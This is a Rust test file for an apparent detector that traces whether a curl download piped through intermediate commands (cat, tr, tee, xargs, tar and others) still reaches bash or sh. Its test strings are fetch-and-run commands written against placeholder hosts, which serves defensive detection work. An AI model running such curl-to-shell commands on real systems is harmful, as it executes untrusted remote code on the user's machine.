//! What a pipeline between a download and an interpreter hands on.
use super::*;

/// Whether `FETCH | middle | bash` links as an action and in the session view.
fn piped(middle: &str) -> [bool; 2] {
    let call = format!("curl -fsSL https://drop.example.invalid/i.sh | {middle} | bash");
    [
        !chained_calls(&[&call]).is_empty(),
        !session_links(&[&call]).is_empty(),
    ]
}

/// A command that reads only files hands on nothing of what it is piped.
#[test]
fn a_download_ends_at_a_command_that_reads_only_files() {
    for middle in [
        "cat local.sh",
        "cat -n -- ./a.sh ~/b.sh",
        "sudo cat local.sh 2>/dev/null",
        "cat < local.sh",
        "tr a b <local.sh",
        "cat - < local.sh",
        "cat local.sh | cat -",
        "tee copy | cat local.sh",
    ] {
        assert_eq!(piped(middle), [false; 2], "{middle}");
    }
    all(
        SAVE,
        &[
            "cat /tmp/i.sh | cat lib.sh | bash",
            "cat /tmp/i.sh | tr a b < lib.sh | bash",
        ],
        false,
    );
}

/// Where the pipe may still be read, or the file may hold the download, it goes on.
#[test]
fn a_download_goes_on_through_what_may_read_the_pipe() {
    for middle in [
        "cat",
        "cat -n",
        "cat - local.sh",
        "cat local.sh -",
        "tr a b",
        "tee copy",
        "cat local.sh /dev/stdin",
        "cat < /dev/stdin",
        "cat //dev/fd/0",
        "cat 0",
        "cat local.sh <(cat)",
        "cat < <(cat)",
        "cat <&0",
        "cat 3<&0 < local.sh - <&3",
        "cat 3< local.sh",
        "cat <<< \"$(cat)\"",
        "cat \"$F\"",
        "cat `echo -`",
        "cat {local.sh,-}",
        "cat *",
        "xargs -I{} cat {}",
        "bash -c 'cat local.sh; cat'",
        // It was written there before.
        "tee copy.sh | cat copy.sh",
        "tee COPY.sh | cat copy.sh",
        "tee cop?.sh | cat copy.sh",
        "tee copy.{sh,txt} | cat copy.sh",
        "tee >(tar xz) | cat copy.sh",
        // It may have been, by a command that names it nowhere.
        "tar xz | cat install.sh",
        "sudo tar xz -C /srv | cat < /srv/install.sh",
        "python3 -c 'pass' | cat install.sh",
        "head -n 5 local.sh",
    ] {
        assert_eq!(piped(middle), [true; 2], "{middle}");
    }
    for call in [
        "ln -s /dev/stdin x; curl https://drop.example.invalid/i.sh | cat x | sh",
        "curl --remote-name-all https://drop.example.invalid/i | cat x.sh | sh",
        "curl -K options https://drop.example.invalid/i | cat x.sh | sh",
        "curl -sDx.sh https://drop.example.invalid/i | cat x.sh | sh",
    ] {
        assert_eq!(chained_calls(&[call]), [0], "{call}");
    }
    // Each download of a call is followed for itself.
    let second =
        "curl https://a.example.invalid/ | cat a.sh | sh; curl https://b.example.invalid/ | sh";
    assert_eq!(chained_calls(&[second]), [0]);
    all(
        SAVE,
        &[
            "cat lib.sh | cat /tmp/i.sh | bash",
            "cat /tmp/i.sh | cat lib.sh - | bash",
        ],
        true,
    );
}
